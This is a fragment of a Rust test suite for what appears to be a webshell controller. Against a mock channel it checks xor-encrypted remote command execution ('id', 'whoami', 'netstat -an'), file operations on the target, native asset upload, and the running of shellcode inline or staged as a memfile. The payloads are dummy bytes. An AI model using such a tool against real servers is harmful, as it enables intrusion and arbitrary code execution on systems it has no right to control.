        let ctx = ws_traffic::CodecContext::new(
            profile.auth.secret_key.as_bytes().to_vec(),
            profile.auth.password.clone(),
        );
        let channel = Arc::new(MockWsChannel {
            codec: codec.clone(),
            ctx,
            state: Mutex::new(MockWsState {
                loaded: HashMap::new(),
                files: HashMap::new(),
                assets: HashMap::new(),
                asset_parts: HashMap::new(),
                requests: Vec::new(),
            }),
        });
        let client = ShellClient::new(profile, codec, channel.clone());
        let driver = WsDriver::new();

        // ping -> BasicInfo
        let info = match driver.execute(&client, Operation::Test).await.unwrap() {
            OperationResult::Basic(b) => b,
            other => panic!("unexpected {other:?}"),
        };
        assert_eq!(info.hostname, "ws-mock");
        assert_eq!(info.user, "root");
        assert_eq!(info.os, "Linux 6.1");

        // cmd is a single call frame
        let out = driver
            .execute(
                &client,
                Operation::Cmd {
                    command: "id".into(),
                },
            )
            .await
            .unwrap()
            .into_stdout()
            .unwrap();
        assert_eq!(out, "ran:id");
        {
            let st = channel.state.lock().unwrap();
            let ops: Vec<String> = st
                .requests
                .iter()
                .map(|r| {
                    format!(
                        "{}:{}",
                        r["op"].as_str().unwrap_or(""),
                        r["method"].as_str().unwrap_or("")
                    )
                })
                .collect();
            assert_eq!(ops, vec!["ping:", "asset:", "call:exec"]);
            assert_eq!(st.requests[1]["name"], "wcmd.dat");
            assert!(
                st.requests[2].get("data").is_some(),
                "first call ships class bytes"
            );
        }

        let out = driver
            .execute(
                &client,
                Operation::Cmd {
                    command: "whoami".into(),
                },
            )
            .await
            .unwrap()
            .into_stdout()
            .unwrap();
        assert_eq!(out, "ran:whoami");
        {
            let st = channel.state.lock().unwrap();
            assert_eq!(st.requests.len(), 4);
            assert!(
                st.requests[3].get("data").is_none(),
                "loaded module sends no class bytes"
            );
        }

        // files: write/read/list/mkdir/delete
        driver
            .execute(
                &client,
                Operation::FileWrite {
                    path: "/app/a.txt".into(),
                    data_b64: b64_encode(b"hello"),
                },
            )
            .await
            .unwrap();
        match driver
            .execute(
                &client,
                Operation::FileRead {
                    path: "/app/a.txt".into(),
                },
            )
            .await
            .unwrap()
        {
            OperationResult::FileData { data_b64 } => {
                assert_eq!(b64_decode(&data_b64).unwrap(), b"hello")
            }
            other => panic!("unexpected {other:?}"),
        }
        match driver
            .execute(
                &client,
                Operation::FileList {
                    path: "/app".into(),
                },
            )
            .await
            .unwrap()
        {
            OperationResult::Files(entries) => {
                assert_eq!(entries.len(), 1);
                assert_eq!(entries[0].name, "a.txt");
                assert_eq!(entries[0].size, 5);
            }
            other => panic!("unexpected {other:?}"),
        }
        driver
            .execute(
                &client,
                Operation::FileMkdir {
                    path: "/app/sub".into(),
                },
            )
            .await
            .unwrap();
        driver
            .execute(
                &client,
                Operation::FileDelete {
                    path: "/app/a.txt".into(),
                },
            )
            .await
            .unwrap();

        // netstat uses cmdexec
        match driver.execute(&client, Operation::Netstat).await.unwrap() {
            OperationResult::Text { text } => assert_eq!(text, "ran:netstat -an"),
            other => panic!("unexpected {other:?}"),
        }

        // ModuleInvoke with method + args
        match driver
            .execute(
                &client,
                Operation::ModuleInvoke {
                    module: "cmdexec".into(),
                    params_json: r#"{"method":"exec","args":{"cmd":"echo mod"}}"#.into(),
                },
            )
            .await
            .unwrap()
        {
            OperationResult::Json { json } => {
                let v: Value = serde_json::from_str(&json).unwrap();
                assert_eq!(v["stdout"], "ran:echo mod");
            }
            other => panic!("unexpected {other:?}"),
        }

        // unknown module -> NotFound mentioning bundled modules (no network round-trip)
        let before = channel.state.lock().unwrap().requests.len();
        let err = driver
            .execute(
                &client,
                Operation::ModuleInvoke {
                    module: "nosuch".into(),
                    params_json: "{}".into(),
                },
            )
            .await
            .unwrap_err();
        assert!(matches!(err, WsError::NotFound(_)), "{err}");
        assert_eq!(channel.state.lock().unwrap().requests.len(), before);
    }

    #[tokio::test]
    async fn shellcode_module_uploads_assets_and_stages_large_input_as_memfile() {
        let profile = ShellProfile {
            id: "ws2".into(),
            url: "http://127.0.0.1:1/runtime".into(),
            runtime: RuntimeKind::Java,
            cryption: "xor".into(),
            auth: ShellAuth {
                password: "pass".into(),
                secret_key: "016key".into(),
                runtime_key: String::new(),
            },
            ..Default::default()
        };
        let codec = ws_traffic::find_codec("xor").unwrap();
        let ctx = ws_traffic::CodecContext::new(
            profile.auth.secret_key.as_bytes().to_vec(),
            profile.auth.password.clone(),
        );
        let channel = Arc::new(MockWsChannel {
            codec: codec.clone(),
            ctx,
            state: Mutex::new(MockWsState {
                loaded: HashMap::new(),
                files: HashMap::new(),
                assets: HashMap::new(),
                asset_parts: HashMap::new(),
                requests: Vec::new(),
            }),
        });
        let client = ShellClient::new(profile, codec, channel.clone());
        let driver = WsDriver::new();
        driver
            .ensure_assets(&client, &["lib64.dat"], true)
            .await
            .unwrap();

        // Small shellcode stays inline (no memfile).
        let small = b64_encode(&[0x90u8; 16]);
        let out = driver
            .call(
                &client,
                "sc1",
                "shellcode",
                "run",
                json!({"shellcodeBase64": small, "type": "local"}),
            )
            .await
            .unwrap();
        assert_eq!(out["success"], true);
        let keys: Vec<String> = out["keys"]
            .as_array()
            .unwrap()
            .iter()
            .map(|v| v.as_str().unwrap().to_string())
            .collect();
        assert!(keys.contains(&"shellcodeBase64".to_string()), "{keys:?}");
        assert!(!keys.contains(&"memfile".to_string()), "{keys:?}");

        // Large shellcode is staged on the target and passed as memfile.
        let large = b64_encode(&vec![0x41u8; 600 * 1024]);
        let out = driver
            .call(
                &client,
                "sc2",
                "shellcode",
                "run",
                json!({"shellcodeBase64": large, "type": "spawn"}),
            )
            .await
            .unwrap();
        assert_eq!(out["success"], true);
        let keys: Vec<String> = out["keys"]
            .as_array()
            .unwrap()
            .iter()
            .map(|v| v.as_str().unwrap().to_string())
            .collect();
        assert!(keys.contains(&"memfile".to_string()), "{keys:?}");
        assert!(!keys.iter().any(|k| k == "shellcodeBase64"), "{keys:?}");
        assert_eq!(out["mem"], "memfile_len=614400");

        // Assets are uploaded exactly once per driver/session.
        let st = channel.state.lock().unwrap();
        let asset_ops = st
            .requests
            .iter()
            .filter(|r| r["op"] == "asset" && r["name"] == "lib64.dat")
            .count();
        let asset_writes = st
            .requests
            .iter()
            .filter(|r| r["op"] == "call" && r["method"] == "write")
            .count();
        assert!(asset_ops >= 1, "native asset uploaded");
        assert!(asset_writes >= 2, "memfile staged in multiple chunks");
        assert_eq!(
            st.assets.get("lib64.dat").map(|v| v.len()),
            Some(bundled_asset_bytes("lib64.dat").len())
        );
    }
}
